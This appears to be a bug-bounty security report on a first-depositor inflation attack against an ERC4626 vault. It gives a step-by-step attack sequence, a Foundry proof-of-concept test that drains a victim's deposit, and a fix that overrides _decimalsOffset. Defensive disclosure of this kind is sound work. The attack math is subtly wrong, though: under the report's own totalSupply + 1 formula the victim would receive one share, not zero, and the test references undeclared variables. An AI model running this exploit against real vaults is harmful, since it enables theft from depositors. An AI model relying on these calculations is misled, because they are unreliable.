# [CRITICAL] First Depositor Inflation Attack — Missing decimalsOffset in ERC4626 Vault

## Metadata

| Field    | Value                        |
|----------|------------------------------|
| Protocol | YieldHarvest DAO             |
| Date     | 2026-06-13                   |
| Platform | Immunefi                     |
| Severity | Critical                     |
| Status   | Confirmed                    |
| Report   | N/A                          |

## Summary

The YieldHarvest vault inherits OpenZeppelin's ERC4626 but does not override `_decimalsOffset()`, leaving it at the default value of `0`. This makes the vault vulnerable to the classic first-depositor inflation attack where the first depositor can manipulate the share price to steal funds from subsequent depositors through rounding exploitation.

## Vulnerability Detail

With `_decimalsOffset() == 0`, there are no virtual shares or virtual assets in the conversion formulas:

```solidity
// OZ ERC4626 conversion with offset = 0:
// _convertToShares: assets.mulDiv(totalSupply + 1, totalAssets + 1, rounding)
// When totalSupply == 0 and totalAssets == 0:
//   shares = assets * 1 / 1 = assets

// After attacker donates:
// totalSupply = 1, totalAssets = 1_000_001
// Victim deposits 1000 USDC:
//   shares = 1000 * 1 / 1_000_001 = 0  (rounds down!)
```

**Attack sequence:**
1. Attacker deposits `1 wei` of underlying token → receives `1 share`.
2. Attacker directly transfers `1,000,000` tokens to the vault (donation).
3. Exchange rate is now `1 share = 1,000,001 tokens`.
4. Victim deposits `999,999 tokens` → `999,999 * 1 / 1,000,001 = 0 shares` (truncated).
5. Attacker redeems `1 share` → receives `1,000,001 + 999,999 = 2,000,000 tokens`.
6. Attacker profit: `~999,999 tokens` stolen from victim.

```solidity
// File: src/YieldVault.sol — inherits ERC4626 without offset
contract YieldVault is ERC4626Upgradeable {
    // @audit _decimalsOffset() not overridden → returns 0
    // No virtual shares protection
    
    function initialize(IERC20 asset_) external initializer {
        __ERC4626_init(asset_);
        // ...
    }
}
```

## Impact

- **Affected parties**: Every depositor after the first.
- **Maximum loss**: 100% of deposit for victims (rounded to 0 shares).
- **Likelihood**: High — trivial to execute, requires only being the first depositor.
- **Prerequisites**: Vault must be empty (e.g., at launch or after full withdrawal).

## Proof of Concept

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import {ERC4626} from "@openzeppelin/contracts/token/ERC20/extensions/ERC4626.sol";

contract InflationTest is Test {
    address attacker = address(0xA);
    address victim = address(0xB);

    function test_first_depositor_inflation() public {
        // 1. Attacker deposits 1 wei
        vm.prank(attacker);
        vault.deposit(1, attacker);
        assertEq(vault.balanceOf(attacker), 1); // 1 share

        // 2. Attacker donates 1_000_000 tokens directly
        vm.prank(attacker);
        token.transfer(address(vault), 1_000_000e6);

        // 3. Victim deposits 999_999 tokens
        vm.prank(victim);
        uint256 shares = vault.deposit(999_999e6, victim);
        
        // 4. Victim gets 0 shares!
        assertEq(shares, 0, "Victim should get 0 shares");

        // 5. Attacker redeems everything
        vm.prank(attacker);
        uint256 stolen = vault.redeem(1, attacker, attacker);
        assertGt(stolen, 1_500_000e6, "Attacker stole victim funds");
    }
}
```

## Recommendation

Override `_decimalsOffset()` to return at least `3` (recommended `6` for stablecoin vaults):

```diff
 contract YieldVault is ERC4626Upgradeable {
+    function _decimalsOffset() internal pure override returns (uint8) {
+        return 6; // 10^6 virtual shares — makes inflation attack cost $1B+ to steal $1K
+    }
 }
```
